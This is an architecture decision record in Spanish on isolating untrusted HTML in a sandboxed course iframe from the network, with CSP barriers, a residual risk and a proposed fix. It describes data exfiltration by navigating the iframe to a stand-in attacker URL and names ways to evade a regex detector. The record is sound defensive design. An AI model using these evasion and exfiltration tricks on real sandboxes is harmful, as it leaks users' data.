# ADR 0003 · Aislamiento de red del HTML no confiable y dependencia de Author

- **Estado:** aceptado con riesgo residual (Forge local, hito 2)
- **Fecha:** 2026-12-18
- **Origen:** dictamen de Auditor - Sol sobre `137c23c` (hallazgo ALTA)

## Contexto
Los recursos `interactivo` y `simulacion` llevan HTML y JS que puede escribir o pegar cualquier persona
(«Código HTML»). Author los muestra en un iframe con `sandbox="allow-scripts allow-forms"`
(`template/src/plugins/web.mjs` de Author), con la URL `{{BASE_URL}}actividades/forge-<id>/index.html`.
El contrato `forge-paquete-v1` exige `requisitos.red = false`: el recurso no debe sacar datos a la red.

## Decisión
Forge pone las barreras que dependen del propio paquete:

| Vía de salida | Barrera | Dónde |
|---|---|---|
| `fetch`, XHR, WebSocket, EventSource, beacon | `connect-src 'none'` | `PACKAGE_CSP`, `src/shared/package.ts` |
| Formularios (también con URL armada en JS) | `form-action 'none'` | `PACKAGE_CSP` |
| `<base>`, `<object>`/`<embed>`, iframes anidados | `base-uri 'none'`, `object-src 'none'`, `frame-src 'none'` | `PACKAGE_CSP` |
| Imágenes, scripts y estilos remotos | `default-src 'self' …` | `PACKAGE_CSP` |
| Navegar el propio marco (`location = url`) en la vista previa | `frame-src` de la app, solo el origen de la vista | `appCsp`, prueba en `tests/vista.test.ts` |
| Navegar el propio marco y WebRTC (diagnóstico) | Expresión regular `NAVEGA` y `RTCPeerConnection` | `src/server/package/validate.ts` |

La expresión regular se queda **solo como diagnóstico**. Avisa en los casos habituales, pero no es una frontera de seguridad:
se evade con una URL o una propiedad armadas en tiempo de ejecución, como `self['loc' + 'ation'] = url`.

## Riesgo residual (dependencia de Author)
Ninguna CSP del documento impide que su código navegue su propio marco. Eso solo lo decide el `frame-src` del documento
que contiene el iframe. Dentro de Author, un paquete exportado puede navegar su iframe a
`https://atacante/?datos=…` y sacar a la red lo que haya leído o calculado.

- **Alcance:** solo los datos que el recurso tiene. Por el sandbox, sin `allow-same-origin` y con origen opaco, no puede leer
  OpenClass, cookies ni almacenamiento del curso. Tampoco puede abrir ventanas ni navegar la pestaña.
- **Dónde no aplica:** en la vista previa de Forge está cerrado, porque `appCsp` restringe `frame-src`.

## Corrección propuesta para Author (tarea aparte, pendiente de aprobación)
Author no puede poner `frame-src` en toda la presentación, porque incrusta webs `https` externas con `oc-l-web`.
Por eso se propone hacerlo solo para el HTML del propio curso:

1. En `crearIframeWeb` (`template/src/plugins/web.mjs`), cuando la URL sea del mismo origen del curso, el iframe sandbox
   cargue un documento intermedio `srcdoc` sin scripts. Ese documento tiene su propia
   `<meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; frame-src <origen del curso>">`
   y dentro el iframe del recurso, con el mismo sandbox `allow-scripts allow-forms`.
   Las banderas del sandbox se suman, así que el recurso conserva exactamente los mismos permisos.
2. Las webs externas (`https` de otro sitio) siguen como hoy.
3. Agregar una prueba en Chromium real con un servidor espía en otro origen. Debe cubrir `location =`,
   `self['loc'+'ation'].href =`, `location.replace`, clic en un enlace, `meta refresh` y una navegación a `data:`.
   Todas deben quedar bloqueadas. La navegación dentro del curso debe seguir funcionando y un caso de control sin el marco
   intermedio debe mostrar que la prueba detecta la fuga.

Hasta que se apruebe y se publique esa corrección, `requisitos.red = false` lo garantiza Forge en la vista previa.
En Author queda como dependencia abierta.

## Consecuencias
- El hito 2 se cierra con este riesgo documentado. No se considera resuelto hasta que Author aplique la corrección.
- No cambian `PACKAGE_CSP`, `AUTHOR_SANDBOX` ni el contrato `forge-paquete-v1`.
